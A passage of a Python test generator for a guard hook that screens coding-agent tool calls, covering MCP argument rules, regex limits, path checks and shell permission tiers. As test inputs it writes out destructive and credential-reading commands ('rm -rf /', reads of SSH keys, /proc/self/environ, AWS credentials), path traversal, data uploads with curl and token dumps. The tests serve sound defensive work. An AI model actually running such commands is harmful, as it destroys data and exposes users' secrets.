                        {
                            "op": "not",
                            "child": {"op": "path_in", "path": "path", "scope": "file_read"},
                        }
                    ],
                }
            ]
        )
    }
    ra_case("mcp path_in relative under not", payload(rf, {"path": "src/a.py"}), envelopes=neg)
    ra_case("mcp path_in dot slash", payload(rf, {"path": "./a.py"}))
    ra_case("mcp path_in not string", payload(rf, {"path": 5}))
    ra_case(
        "mcp path_in list inside",
        payload("mcp__fs__read_many", {"paths": ["/work/a", "/work/b"]}),
    )
    ra_case(
        "mcp path_in list one outside",
        payload("mcp__fs__read_many", {"paths": ["/work/a", "/home/user/.aws/credentials"]}),
    )
    ra_case(
        "mcp path_in write scope",
        payload("mcp__fs__write_file", {"path": "/work/out/a.txt"}),
    )
    ra_case(
        "mcp path_in write scope outside",
        payload("mcp__fs__write_file", {"path": "/work/a.txt"}),
    )
    rroot = {
        "default": envelope(
            mcp_allowlist=["fs/list_dir"],
            file_read=["{ROOT}/work/**"],
            file_write=["{ROOT}/work/**"],
        )
    }
    rfiles = {
        "outside/secret": {"text": "x"},
        "work/a": {"text": "x"},
        "work/d": {"dir": True},
        "work/d/f": {"text": "x"},
        "outside/dir": {"dir": True},
    }

    def rr_case(name: str, inp: Any, **kw: Any) -> None:
        kw.setdefault("envelopes", rroot)
        add(
            mk(
                name,
                payload("mcp__fs__list_dir", inp, cwd="{ROOT}/work"),
                files=rfiles,
                tags=["mcp", "mcp-args"],
                **kw,
            )
        )

    rr_case("mcp read existing outside", {"path": "{ROOT}/outside/secret"})
    rr_case("mcp read existing inside", {"path": "{ROOT}/work/a"})
    rr_case("mcp read nonexistent abs", {"path": "{ROOT}/outside/nothing-here"})
    rr_case("mcp read relative is not a path", {"path": "outside/secret"})
    rr_case("mcp read directory outside", {"path": "{ROOT}/outside/dir"})
    rr_case("mcp read directory inside", {"path": "{ROOT}/work/d"})
    rr_case(
        "mcp read directory one level glob",
        {"path": "{ROOT}/work/d"},
        envelopes={
            "default": envelope(mcp_allowlist=["fs/list_dir"], file_read=["{ROOT}/work/d/*"])
        },
    )
    rr_case("mcp read nested list", {"opts": {"paths": ["{ROOT}/work/a", "{ROOT}/outside/secret"]}})
    rr_case("mcp read home tilde missing", {"path": "~/nothing-here-w3"})
    big_args = {"repo": "acme/app", "number": 3, "x": "y" * 262145}
    ra_case("mcp cap size", payload(gi, big_args))
    ra_case("mcp cap size allowlist", payload("mcp__fs__other", {"x": "y" * 262145}))
    deep: Any = "end"
    for _ in range(65):
        deep = {"a": deep}
    ra_case("mcp cap depth", payload("mcp__fs__other", deep))
    deep_ok: Any = "end"
    for _ in range(63):
        deep_ok = {"a": deep_ok}
    ra_case("mcp cap depth ok", payload("mcp__fs__other", deep_ok))
    ra_case("mcp two rules conjunction", payload("mcp__glob__one", {"q": "a", "r": 1}))
    ra_case("mcp two rules conjunction denied", payload("mcp__glob__one", {"q": "b", "r": 1}))
    ra_case("mcp two rules unknown key", payload("mcp__glob__one", {"q": "a", "z": 1}))
    ra_case("mcp glob rule", payload("mcp__glob__two", {"q": 1}))
    ra_case("mcp glob rule denied", payload("mcp__glob__two", {"zz": 1}))
    ra_case(
        "mcp tool with slash not matched by glob",
        payload("mcp__glob__a/b", {"zz": 1}),
    )
    # -- review round 1: whole-string regexes, non-object arguments, path_in
    # values a server could read another way, host-flattened tool names ----
    rx_rules = [
        {"tool": "rx/exact", "args": [{"op": "matches", "path": "repo", "regex": "^acme/app$"}]},
        {"tool": "rx/open", "args": [{"op": "matches", "path": "repo", "regex": "acme/.*"}]},
        {"tool": "rx/alt", "args": [{"op": "matches", "path": "r", "regex": "^a|.*$"}]},
        {"tool": "rx/group", "args": [{"op": "matches", "path": "r", "regex": "^(?:a|b)$"}]},
        {"tool": "rx/not", "args": [{"op": "not_matches", "path": "r", "regex": "evil"}]},
        {"tool": "rx/flag", "args": [{"op": "matches", "path": "r", "regex": "(?i)acme"}]},
        {"tool": "none/list", "known": [], "args": []},
        {"tool": "none/not", "args": [{"op": "not", "child": {"op": "exists", "path": "x"}}]},
        {
            "tool": "px/read",
            "args": [{"op": "path_in", "path": "path", "scope": "file_read"}],
        },
        {
            "tool": "github/get_issue",
            "args": [{"op": "in_set", "path": "repo", "values": ["acme/app"]}],
        },
    ]
    rx = {
        "default": envelope(
            mcp_allowlist=["opencode/*", "pi/*", "fs/open"],
            mcp_rules=rx_rules,
            file_read=["/work/**"],
        )
    }
    rx_lit = {
        "default": envelope(
            mcp_allowlist=["opencode/github_get_issue"],
            mcp_rules=rx_rules,
        )
    }

    def rx_case(name: str, stdin: str, **kw: Any) -> None:
        kw.setdefault("envelopes", rx)
        add(mk(name, stdin, tags=["mcp", "mcp-args", "mcp-round1"], **kw))

    for rname, tool, val in [
        ("exact", "rx__exact", "acme/app"),
        ("exact newline", "rx__exact", "acme/app\n"),
        ("exact prefix", "rx__exact", "xacme/app"),
        ("open", "rx__open", "acme/app"),
        ("open evil prefix", "rx__open", "evil/acme/app"),
        ("open newline", "rx__open", "acme/app\n"),
        ("open empty", "rx__open", ""),
    ]:
        rx_case(f"mcp regex {rname}", payload(f"mcp__{tool}", {"repo": val}))
    for rname, tool, val in [
        ("alt any", "rx__alt", "evil"),
        ("group b", "rx__group", "b"),
        ("group ab", "rx__group", "ab"),
        ("group newline", "rx__group", "b\n"),
        ("not hit", "rx__not", "evil"),
        ("not inside", "rx__not", "an evil one"),
        ("flag full", "rx__flag", "ACME"),
        ("flag partial", "rx__flag", "acme corp"),
    ]:
        rx_case(f"mcp regex {rname}", payload(f"mcp__{tool}", {"r": val}))

    for label, inp in [
        ("list", ["--all"]),
        ("string", '{"all": 1}'),
        ("number", 7),
        ("empty list", []),
        ("empty string", ""),
        ("zero", 0),
        ("false", False),
    ]:
        rx_case(f"mcp rule args {label}", payload("mcp__none__list", inp))
        rx_case(f"mcp rule not-rule args {label}", payload("mcp__none__not", inp))
    rx_case("mcp rule args null", payload("mcp__none__list", None, tool_input=None))
    rx_case("mcp rule args null not-rule", payload("mcp__none__not", None, tool_input=None))
    rx_case("mcp rule args empty object", payload("mcp__none__list", {}))
    rx_case("mcp rule args absent", payload("mcp__none__list", None))
    rx_case("mcp rule args object not rule", payload("mcp__none__not", {"y": 1}))
    rx_case("mcp allowlist args list", payload("mcp__fs__open", ["x"]))
    rx_case("mcp allowlist args null", payload("mcp__fs__open", None, tool_input=None))
    for fmt_ in ("hermes", "openclaw"):
        for label, a in (("list", ["x"]), ("string", "x"), ("null", None)):
            rx_case(
                f"mcp rule args {label} {fmt_}",
                json.dumps({"tool": "mcp__none__list", "args": a, "session_id": "s1"}),
                fmt=fmt_,
            )
    rx_case(
        "mcp rule args input key list",
        json.dumps({"tool_name": "mcp__none__list", "input": ["x"], "session_id": "s1"}),
    )
    rx_case(
        "mcp allowlist args list pi",
        payload("none__list", ["x"]),
        fmt="pi",
    )

    pin = "mcp__px__read"
    for label, val in [
        ("file uri", "file:///etc/passwd"),
        ("https uri", "https://x/y"),
        ("drive", "C:/Windows/x"),
        ("drive relative", "c:x"),
        ("backslash dotdot", "..\\..\\etc\\passwd"),
        ("backslash", "src\\a.py"),
        ("leading space", " /etc/passwd"),
        ("leading space inside", " /work/a"),
        ("trailing newline", "/work/a\n"),
        ("trailing space relative", "src/a.py "),
        ("tab", "\t/work/a"),
        ("nul", "src/a\u0000.py"),
        ("dotdot relative", "../x"),
        ("dotdot nested", "src/../../x"),
        ("dotdot inside", "src/../a.py"),
        ("dotdot end", "src/.."),
        ("neighbor relative", "src/a.py"),
        ("neighbor dots in name", "src/a..b"),
        ("neighbor absolute", "/work/src/a.py"),
        ("neighbor absolute dotdot", "/work/src/../a.py"),
        ("neighbor colon after slash", "src/a:b"),
    ]:
        rx_case(f"mcp path_in {label}", payload(pin, {"path": val}))
    rx_case(
        "mcp path_in list one bad",
        payload(pin, {"path": ["/work/a", "file:///etc/passwd"]}),
    )

    rx_case(
        "mcp host name opencode wildcard",
        payload("mcp__opencode__github_get_issue", {"repo": "evil/app"}),
        fmt="opencode",
    )
    rx_case(
        "mcp host name opencode wildcard good args",
        payload("mcp__opencode__github_get_issue", {"repo": "acme/app"}),
        fmt="opencode",
    )
    rx_case(
        "mcp host name opencode other tool",
        payload("mcp__opencode__slack_post", {"text": "hi"}),
        fmt="opencode",
    )
    rx_case(
        "mcp host name opencode literal entry",
        payload("mcp__opencode__github_get_issue", {"repo": "evil/app"}),
        fmt="opencode",
        envelopes=rx_lit,
    )
    rx_case(
        "mcp host name pi wildcard",
        payload("github_get_issue", {"repo": "evil/app"}),
        fmt="pi",
    )
    rx_case(
        "mcp host name pi other tool",
        payload("slack_post", {"text": "hi"}),
        fmt="pi",
    )

    # -- review round 2: a rule regex runs on RE2 (a pattern RE2 cannot compile
    # denies; the old backtracking shapes answer at once), the 4096 cap, and the
    # host-name guard binds wildcard rules and compares loosely -----------------
    r2_rules = [
        {"tool": "r2/bal", "args": [{"op": "matches", "path": "r", "regex": "^a)|(b$"}]},
        {"tool": "r2/bal2", "args": [{"op": "matches", "path": "r", "regex": "x)|(?:.*"}]},
        {"tool": "r2/alt", "args": [{"op": "matches", "path": "r", "regex": "^(a|aa)+$"}]},
        {"tool": "r2/nest", "args": [{"op": "matches", "path": "r", "regex": "^(a+)+$"}]},
        {"tool": "r2/star", "args": [{"op": "not_matches", "path": "r", "regex": "^(.*)*$"}]},
        {"tool": "r2/ok", "args": [{"op": "matches", "path": "r", "regex": "^[a-z0-9_-]{1,64}$"}]},
        {"tool": "r2/word", "args": [{"op": "matches", "path": "r", "regex": "^(foo|bar)+$"}]},
        {"tool": "r2/long", "args": [{"op": "not_matches", "path": "r", "regex": "^evil$"}]},
        {"tool": "r2/look", "args": [{"op": "matches", "path": "r", "regex": "^(?=a)a$"}]},
        {
            "tool": "r2/lookbehind",
            "args": [{"op": "not_matches", "path": "r", "regex": "^(?<=a)b$"}],
        },
        {
            "tool": "r2/back",
            "args": [{"op": "matches", "path": "r", "regex": "^(a)" + chr(92) + "1$"}],
        },
        {"tool": "r2/rep", "args": [{"op": "matches", "path": "r", "regex": "^a{1001}$"}]},
        {"tool": "r2/poly", "args": [{"op": "matches", "path": "r", "regex": "^a*a*a*a*b$"}]},
        {
            "tool": "r2/digits",
            "args": [{"op": "matches", "path": "r", "regex": "^" + chr(92) + "d+$"}],
        },
        {
            "tool": "r2/word2",
            "args": [{"op": "matches", "path": "r", "regex": "^" + chr(92) + "w+$"}],
        },
        {
            "tool": "r2/space",
            "args": [{"op": "matches", "path": "r", "regex": "^a" + chr(92) + "sb$"}],
        },
        {
            "tool": "r2/endz",
            "args": [{"op": "matches", "path": "r", "regex": "^a" + chr(92) + "Z"}],
        },
        {
            "tool": "r2/uni",
            "args": [{"op": "matches", "path": "r", "regex": "^a" + chr(92) + "u0041$"}],
        },
        {"tool": "r2/nestclass", "args": [{"op": "matches", "path": "r", "regex": "^[[a]]$"}]},
        {"tool": "r2/setop", "args": [{"op": "matches", "path": "r", "regex": "^[a&&b]$"}]},
        {
            "tool": "r2/boundary",
            "args": [
                {"op": "matches", "path": "r", "regex": "^" + chr(92) + "bfoo" + chr(92) + "b$"}
            ],
        },
        {
            "tool": "r2/ci",
            "args": [{"op": "matches", "path": "r", "regex": "^(?i)stra" + chr(0xDF) + "e$"}],
        },
        {
            "tool": "github/get_issue",
            "args": [{"op": "in_set", "path": "repo", "values": ["acme/app"]}],
        },
        {"tool": "Cased/Tool", "args": [{"op": "in_set", "path": "repo", "values": ["acme/app"]}]},
        {
            "tool": "opencode/*",
            "args": [{"op": "not_matches", "path": "repo", "regex": "^secret$"}],
        },
    ]
    r2 = {
        "default": envelope(
            mcp_allowlist=["opencode/*", "pi/*"],
            mcp_rules=r2_rules,
        )
    }

    def r2_case(name: str, stdin: str, **kw: Any) -> None:
        kw.setdefault("envelopes", r2)
        add(mk(name, stdin, tags=["mcp", "mcp-args", "mcp-round2"], **kw))

    for label, tool, val in [
        ("unbalanced prefix", "r2__bal", "aEVIL"),
        ("unbalanced exact", "r2__bal", "b"),
        ("unbalanced stray", "r2__bal2", "evil"),
        ("alt overlap", "r2__alt", "a" * 40 + "!"),
        ("alt overlap match", "r2__alt", "aaa"),
        ("alt overlap 4096", "r2__alt", "a" * 4096),
        ("alt overlap 4096 miss", "r2__alt", "a" * 4095 + "!"),
        ("nested", "r2__nest", "a" * 40 + "!"),
        ("nested match", "r2__nest", "aaa"),
        ("nested 4096 miss", "r2__nest", "a" * 4095 + "!"),
        ("star group", "r2__star", "a" * 40 + "!"),
        ("star group 4096", "r2__star", "a" * 4096),
        ("poly 4096 miss", "r2__poly", "a" * 4096),
        ("poly 4096 hit", "r2__poly", "a" * 4095 + "b"),
        ("lookahead", "r2__look", "a"),
        ("lookbehind", "r2__lookbehind", "b"),
        ("backreference", "r2__back", "aa"),
        ("repeat over 1000", "r2__rep", "a" * 1001),
        ("digits ascii", "r2__digits", "123"),
        ("digits arabic", "r2__digits", chr(0x663)),
        ("word ascii", "r2__word2", "ab_1"),
        ("word accent", "r2__word2", "caf" + chr(0xE9)),
        ("space inside", "r2__space", "a b"),
        ("space nbsp", "r2__space", "a" + chr(0xA0) + "b"),
        ("end of text hit", "r2__endz", "a"),
        ("end of text newline", "r2__endz", "a\n"),
        ("unicode escape hit", "r2__uni", "aA"),
        ("unicode escape miss", "r2__uni", "ab"),
        ("nested class literal", "r2__nestclass", "a]"),
        ("nested class union", "r2__nestclass", "a"),
        ("set operator literal", "r2__setop", "&"),
        ("set operator miss", "r2__setop", "b"),
        ("word boundary", "r2__boundary", "foo"),
        ("case fold", "r2__ci", "STRA" + chr(0xDF) + "E"),
        ("benign class", "r2__ok", "ok_name-1"),
        ("benign class upper", "r2__ok", "UPPER"),
        ("benign class empty", "r2__ok", ""),
        ("benign word", "r2__word", "foobar"),
        ("benign word miss", "r2__word", "foobaz"),
        ("long 4096", "r2__long", "a" * 4096),
        ("long 4097", "r2__long", "a" * 4097),
        ("long 5000", "r2__long", "a" * 5000),
        ("long multibyte 4096", "r2__long", "\u00e9" * 4096),
        ("long multibyte 4097", "r2__long", "\u00e9" * 4097),
    ]:
        r2_case(f"mcp regex check {label}", payload(f"mcp__{tool}", {"r": val}))
    for label, tool, a in [
        ("wildcard finds rule bad", "mcp__opencode__github_get_issue", {"repo": "evil"}),
        ("wildcard finds rule good", "mcp__opencode__github_get_issue", {"repo": "acme/app"}),
        ("wildcard secret", "mcp__opencode__github_get_issue", {"repo": "secret"}),
        ("wildcard other tool", "mcp__opencode__slack_post", {"repo": "x"}),
        ("wildcard other tool secret", "mcp__opencode__slack_post", {"repo": "secret"}),
        ("cased flat", "mcp__opencode__cased_Tool", {"repo": "evil"}),
        ("cased flat good", "mcp__opencode__cased_Tool", {"repo": "acme/app"}),
        ("upper server part", "mcp__opencode__GITHUB_get_issue", {"repo": "evil"}),
    ]:
        r2_case(f"mcp host name {label} opencode", payload(tool, a), fmt="opencode")
    for label, tool, a in [
        ("pi cased server", "GitHub_get_issue", {"repo": "evil"}),
        ("pi dash", "github-get_issue", {"repo": "evil"}),
        ("pi dash good", "github-get_issue", {"repo": "acme/app"}),
        ("pi plain", "github_get_issue", {"repo": "evil"}),
        ("pi plain good", "github_get_issue", {"repo": "acme/app"}),
        ("pi double underscore", "github__get_issue", {"repo": "evil"}),
    ]:
        r2_case(f"mcp host name {label}", payload(tool, a), fmt="pi")

    # -- review round 3: a rule regex is one small subset; anything else
    # denies with one reason (F1, F2). Each attack has a benign neighbour. ----
    bs = chr(92)
    r3_attacks = [
        ("xflag", "matches", "(?x)a|.*", "evil"),
        ("bigu", "matches", bs + "U00000061", "a"),
        ("uflag", "matches", "(?u)a", "a"),
        ("recursion", "matches", "(?R)a", "a"),
        ("flagoff", "matches", "(?-u:a)", "a"),
        ("dashdash", "matches", "[a--b]", "a"),
        ("rangeset", "not_matches", "[!--/]", "#"),
        ("rangeset2", "not_matches", "[a-c--b]", "b"),
        ("wordset", "not_matches", "[" + bs + "w--_]", "_"),
        ("pascii", "matches", bs + "p{Ascii}", "a"),
        ("pupper", "matches", bs + "p{ASCII}", "a"),
        ("pgreek", "matches", bs + "p{greek}", "a"),
        ("pletter", "matches", bs + "p{Letter}", "a"),
        ("pcn", "matches", bs + "p{Cn}", "a"),
        ("pgc", "matches", bs + "p{gc=Lu}", "A"),
        ("palpha", "matches", bs + "p{Alphabetic}", "a"),
        ("pshort", "matches", bs + "pL", "a"),
        ("pgreekcap", "matches", bs + "p{Greek}", "a"),
        ("ncase", "matches", "(?i:a)", "A"),
        ("midflag", "matches", "a(?i)b", "aB"),
        ("named", "matches", "(?P<n>a)", "a"),
        ("hex", "matches", bs + "x41", "A"),
        ("quote", "matches", bs + "Qa.b" + bs + "E", "a.b"),
        ("badrange", "matches", "[z-a]", "m"),
        ("bareopen", "matches", "a{,5}", "aa"),
        ("leadzero", "matches", "a{01}", "a"),
        ("doublequant", "matches", "a**", "a"),
        ("quantcaret", "matches", "^*a", "a"),
        ("posix", "matches", "[[:alpha:]]", "a"),
        ("sizecap", "matches", "a{1000}b{1000}c", "x"),
    ]
    r3_benign = [
        ("class", "matches", "^[a-z0-9_-]{1,64}$", "ok_name-1"),
        ("prefix", "matches", "^acme/.+$", "acme/app"),
        ("caseless", "matches", "(?i)^readme" + bs + ".md$", "README.MD"),
        ("verbs", "matches", "^(get|list)_[a-z_]+$", "list_issues"),
        ("verbs miss", "matches", "^(get|list)_[a-z_]+$", "delete_all"),
        ("escaped angle", "matches", "^" + bs + "<a" + bs + ">$", "<a>"),
        ("ascii digits", "matches", "^" + bs + "d+$", chr(0x663)),
        ("trailing dash", "matches", "^[a-c-]+$", "a-c"),
        ("range ok", "matches", "[a-b]", "a"),
        ("range punct ok", "matches", "[!-/]", "#"),
        ("range letters ok", "matches", "[a-c]", "b"),
        ("word dash ok", "matches", "[" + bs + "w-]", "_"),
        ("caseless ok", "matches", "(?i)a", "A"),
        ("word ok", "matches", bs + "w", "a"),
        ("group ok", "matches", "(?:a|b){2}", "ab"),
        ("lazy ok", "matches", "a+?", "aaa"),
    ]
    r3 = {
        "default": envelope(
            mcp_allowlist=["opencode/*", "pi/*"],
            mcp_rules=[
                {
                    "tool": f"r3/{name.replace(' ', '_')}",
                    "args": [{"op": op, "path": "r", "regex": rx}],
                }
                for name, op, rx, _ in r3_attacks + r3_benign
            ],
        )
    }
    for name, _op, _rx, val in r3_attacks + r3_benign:
        add(
            mk(
                f"mcp regex subset {name}",
                payload(f"mcp__r3__{name.replace(' ', '_')}", {"r": val}),
                envelopes=r3,
                tags=["mcp", "mcp-args", "mcp-round3"],
            )
        )

    codex = {
        "hook_event_name": "PreToolUse",
        "model": "gpt-5-codex",
        "permission_mode": "default",
        "turn_id": "turn_1",
        "tool_use_id": "call_1",
        "transcript_path": "/home/user/.codex/sessions/s1.jsonl",
    }
    ra_case("mcp rule codex shape denied", payload(gi, {"repo": "evil/app", "number": 3}, **codex))
    ra_case("mcp rule codex shape allowed", payload(gi, {"repo": "acme/app", "number": 3}, **codex))
    bad = {"repo": "evil/app", "number": 3}
    good = {"repo": "acme/app", "number": 3}
    ra_case("mcp rule pi denied", payload(gi, bad), fmt="pi")
    ra_case("mcp rule pi allowed", payload(gi, good), fmt="pi")
    ra_case(
        "mcp rule opencode denied",
        payload("mcp__opencode__github_get_issue", {"repo": "evil/app"}),
        fmt="opencode",
    )
    ra_case(
        "mcp rule opencode allowed",
        payload("mcp__opencode__github_get_issue", {"repo": "acme/app"}),
        fmt="opencode",
    )
    for fmt_ in ("hermes", "openclaw"):
        for label, args_ in (("denied", bad), ("allowed", good)):
            ra_case(
                f"mcp rule {fmt_} {label}",
                json.dumps({"tool": gi, "args": args_, "session_id": "s1", "cwd": "/work"}),
                fmt=fmt_,
            )

    def patch(text: Any, **kw: Any) -> str:
        return payload("mcp__opencode__apply_patch", {"patchText": text}, **kw)

    ap_narrow = {"default": envelope(file_write=["/work/src/**"])}
    for name, pl in [
        (
            "apply_patch add inside",
            patch("*** Begin Patch\n*** Add File: src/a.txt\n+x\n*** End Patch"),
        ),
        (
            "apply_patch update outside",
            patch("*** Begin Patch\n*** Update File: ../etc/x\n@@\n-a\n+b\n*** End Patch"),
        ),
        (
            "apply_patch mixed tiers",
            patch(
                "*** Begin Patch\n*** Update File: src/a.py\n*** Add File: docs/b.md\n"
                "*** Delete File: /srv/c\n*** End Patch"
            ),
        ),
        (
            "apply_patch move",
            patch(
                "*** Begin Patch\n*** Update File: src/a.py\n*** Move to: other/a.py\n*** End Patch"
            ),
        ),
        (
            "apply_patch no cwd",
            patch("*** Begin Patch\n*** Add File: src/a.txt\n*** End Patch", cwd=None),
        ),
        (
            "apply_patch relative cwd",
            patch("*** Begin Patch\n*** Add File: src/a.txt\n*** End Patch", cwd="work"),
        ),
        ("apply_patch no header", patch("*** Begin Patch\n+x\n*** End Patch")),
        ("apply_patch no end", patch("*** Begin Patch\n*** Add File: src/a.txt\n")),
        ("apply_patch not text", patch(["*** Begin Patch"])),
        (
            "apply_patch padded",
            patch("  \n *** Begin Patch \n*** Add File:  src/a.txt  \n *** End Patch\n\n"),
        ),
        (
            "apply_patch heredoc",
            patch("<<'EOF'\n*** Begin Patch\n*** Add File: src/a.txt\n*** End Patch\nEOF"),
        ),
        (
            "apply_patch floor",
            patch("*** Begin Patch\n*** Add File: /home/user/.config/coppice/p.py\n*** End Patch"),
        ),
        (
            "apply_patch opencode plugin",
            patch(
                "*** Begin Patch\n*** Update File: src/a.py\n"
                "*** Add File: .opencode/plugin/x.ts\n*** End Patch"
            ),
        ),
    ]:
        add(mk(name, pl, fmt="opencode", envelopes=ap_narrow, env=WS, tags=["apply_patch"]))

    # -- Codex pins (PK-7): the documented fields; apply_patch under its own
    # name reads tool_input.command; update_plan stays unrecognized.
    cx = {
        "hook_event_name": "PreToolUse",
        "model": "gpt-5-codex",
        "permission_mode": "default",
        "turn_id": "turn_1",
        "tool_use_id": "call_1",
        "transcript_path": "/home/user/.codex/sessions/s1.jsonl",
    }
    cx_patch_in = "*** Begin Patch\n*** Update File: /work/a.py\n@@\n-x\n+y\n*** End Patch\n"
    cx_patch_out = "*** Begin Patch\n*** Update File: /etc/hosts\n@@\n-x\n+y\n*** End Patch\n"
    cx_env = {"default": envelope(file_write=["/work/**"])}
    for name, pl in [
        ("codex bash", payload("Bash", {"command": "ls"}, **cx)),
        ("codex apply_patch inside", payload("apply_patch", {"command": cx_patch_in}, **cx)),
        ("codex apply_patch outside", payload("apply_patch", {"command": cx_patch_out}, **cx)),
        (
            "codex apply_patch heredoc",
            payload(
                "apply_patch",
                {"command": "cat <<'EOF'\n" + cx_patch_out.rstrip("\n") + "\nEOF"},
                **cx,
            ),
        ),
        ("codex apply_patch no text", payload("apply_patch", {}, **cx)),
        (
            "codex apply_patch opencode field",
            payload("apply_patch", {"patchText": cx_patch_in}, **cx),
        ),
        ("codex update_plan", payload("update_plan", {"plan": []}, **cx)),
    ]:
        add(mk(name, pl, envelopes=cx_env, env=WS, tags=["codex"]))
    add(
        mk(
            "codex join keys in tree",
            payload("Read", {"file_path": "/work/a"}, **cx),
            envelopes=cx_env,
            env=WS,
            tags=["codex", "tree"],
        )
    )
    add(
        mk(
            "codex apply_patch under another format",
            payload("apply_patch", {"command": cx_patch_in}, **cx),
            fmt="pi",
            envelopes=cx_env,
            env=WS,
            tags=["codex"],
        )
    )

    # -- formats -------------------------------------------------------------
    deny_bash = bash("rm -rf /")
    for fmt in ("hermes", "openclaw", "pi", "opencode", "codex", "nosuchhost"):
        add(mk(f"format {fmt} deny", deny_bash, fmt=fmt, tags=["format"]))
        add(mk(f"format {fmt} allow", bash("ls"), fmt=fmt, tags=["format"]))
    add(mk("hermes audit deny", deny_bash, fmt="hermes", mode="audit", tags=["format"]))
    # The old name of audit mode: argparse refuses it with one line, and
    # each format denies (the warden fails closed on a bad argv).
    for f_ in ("claude", "pi", "opencode", "hermes", "openclaw"):
        add(mk(f"old shadow mode {f_}", deny_bash, fmt=f_, mode="shadow", tags=["argv"]))
    add(
        mk(
            "old shadow mode equals",
            deny_bash,
            mode=None,
            extra_args=["--mode=shadow"],
            tags=["argv"],
        )
    )
    add(
        mk(
            "old shadow mode prefix",
            deny_bash,
            mode=None,
            extra_args=["--mo", "shadow"],
            tags=["argv"],
        )
    )
    add(
        mk(
            "old shadow in config",
            deny_bash,
            mode=None,
            config="warden_mode: shadow\n",
            tags=["argv"],
        )
    )
    add(
        mk(
            "hermes shape",
            json.dumps(
                {
                    "event": "pre_tool_call",
                    "tool": "shell",
                    "args": {"command": "ls"},
                    "session_id": "s1",
                }
            ),
            fmt="hermes",
            tags=["format", "shell"],
        )
    )
    add(mk("pi read", payload("read", {"path": "/work/a"}), fmt="pi", tags=["format", "read"]))
    add(mk("pi grep is mcp", payload("grep", {"pattern": "x"}), fmt="pi", tags=["format", "mcp"]))
    add(
        mk(
            "pi lowercase under claude",
            payload("read", {"path": "/work/a"}),
            tags=["format", "unknown"],
        )
    )
    add(
        mk(
            "opencode filePath",
            payload("write", {"filePath": "src/x.ts", "content": "x"}),
            fmt="pi",
            tags=["format", "write"],
        )
    )

    # -- paths ---------------------------------------------------------------
    add(mk("relative path with cwd", payload("Read", {"file_path": "src/a.py"}), tags=["paths"]))
    add(
        mk(
            "relative path no cwd",
            payload("Read", {"file_path": "src/a.py"}, cwd=None),
            tags=["paths"],
        )
    )
    add(
        mk(
            "relative path relative cwd",
            payload("Read", {"file_path": "a.py"}, cwd="work"),
            tags=["paths"],
        )
    )
    add(mk("dotdot path", payload("Read", {"file_path": "/work/../etc/passwd"}), tags=["paths"]))
    add(mk("tilde path", payload("Read", {"file_path": "~/notes.txt"}), tags=["paths"]))
    add(
        mk(
            "dollar home path",
            payload("Write", {"file_path": "$HOME/x.txt", "content": "x"}),
            tags=["paths"],
        )
    )
    add(mk("tilde user path", payload("Read", {"file_path": "~root/x"}), tags=["paths"]))
    add(mk("unicode path", payload("Read", {"file_path": "/work/café.txt"}), tags=["paths"]))
    add(
        mk(
            "credential read",
            payload("Read", {"file_path": "/home/user/.ssh/id_rsa"}),
            env=WS,
            tags=["paths", "tier"],
        )
    )
    add(
        mk(
            "proc environ read",
            payload("Read", {"file_path": "/proc/self/environ"}),
            env=WS,
            tags=["paths", "tier"],
        )
    )
    add(
        mk(
            "pem read",
            payload("Read", {"file_path": "/work/certs/Server.PEM"}),
            envelopes={"default": envelope(file_read=["/work/src/**"])},
            env=WS,
            tags=["paths", "tier"],
        )
    )

    # -- tiers with a workspace ---------------------------------------------
    narrow = {
        "default": envelope(
            file_read=["/work/src/**"], file_write=["/work/allowed/**"], shell_allowlist=["ls"]
        )
    }
    for name, pl in [
        ("tier write inside", payload("Write", {"file_path": "/work/other.txt", "content": "x"})),
        (
            "tier write git dir",
            payload("Write", {"file_path": "/work/.git/config", "content": "x"}),
        ),
        ("tier write outside", payload("Write", {"file_path": "/srv/x", "content": "x"})),
        ("tier read inside", payload("Read", {"file_path": "/work/README.md"})),
        ("tier read git dir", payload("Read", {"file_path": "/work/.git/HEAD"})),
        ("tier env file", payload("Read", {"file_path": "/work/.env.local"})),
        ("tier config dir", payload("Read", {"file_path": "/home/user/.config/gh/hosts.yml"})),
        ("tier pytest", bash("pytest -q tests/test_a.py")),
        ("tier pytest bad flag", bash("pytest --junitxml=out.xml")),
        ("tier git log", bash("git log --oneline -5")),
        ("tier git push force", bash("git push --force origin main")),
        ("tier git push", bash("git push origin main")),
        ("tier git commit file", bash("git commit -F /work/msg.txt")),
        ("tier git rev path", bash("git show HEAD:../secret")),
        ("tier curl get", bash("curl -sL https://example.com/a")),
        ("tier curl upload", bash("curl -d @/work/data https://example.com")),
        ("tier curl output", bash("curl -o out.html https://example.com")),
        ("tier rm", bash("rm -rf build")),
        ("tier kubectl", bash("kubectl apply -f x.yaml")),
        ("tier env", bash("env")),
        ("tier gh auth", bash("gh auth token")),
        ("tier gh pr", bash("gh pr create")),
        ("tier npm publish", bash("npm publish")),
        ("tier npm test", bash("npm test")),
        ("tier mkdir", bash("mkdir -p /work/newdir")),
        ("tier touch outside", bash("touch /etc/x")),
        ("tier cat home", bash("cat /home/user/notes")),
        ("tier grep home", bash("grep -r token /home/user")),
        ("tier find", bash("find /work -name '*.py'")),
        ("tier find exec", bash("find /work -exec rm {} ;")),
        ("tier jq env", bash("jq -n env")),
        ("tier head count", bash("head -5 /work/src/a.py")),
        ("tier dollar word", bash("cat $FILE")),
        ("tier glob word", bash("cat *.py")),
        ("tier go test", bash("go test -v ./...")),
        ("tier cargo test", bash("cargo test --release -- --nocapture")),
        ("tier uv pytest", bash("uv run --no-sync pytest -q")),
        ("tier python -m pytest", bash("python3 -m pytest -x")),
        ("tier ruff", bash("ruff check src")),
        ("tier stash drop", bash("git stash drop")),
        ("tier checkout branch", bash("git checkout -b feature")),
        ("tier checkout file", bash("git checkout -- a.py")),
        ("tier fetch refspec", bash("git fetch origin +main:main")),
        ("tier branch list", bash("git branch -a")),
        ("tier tag", bash("git tag v1")),
        ("tier unquoted tilde", bash("cat ~root/x")),
        ("webfetch tier", payload("WebFetch", {"url": "https://example.com"})),
        ("mcp tier", payload("mcp__slack__post", {"text": "x"})),
    ]:
        add(mk(name, pl, envelopes=narrow, env=WS, tags=["tier"]))
    add(
        mk(
            "tier write inside no project dir",
            payload("Write", {"file_path": "/work/other.txt", "content": "x"}),
            envelopes=narrow,
            tags=["tier"],
        )
    )
    add(
        mk(
            "tier cwd outside project",
            payload("Write", {"file_path": "/work/o.txt", "content": "x"}, cwd="/srv"),
            envelopes=narrow,
            env=WS,
            tags=["tier"],
        )
    )

    # -- compound shell ------------------------------------------------------
    dec = {"default": envelope(shell_allow_decomposition=True)}
    compound = [
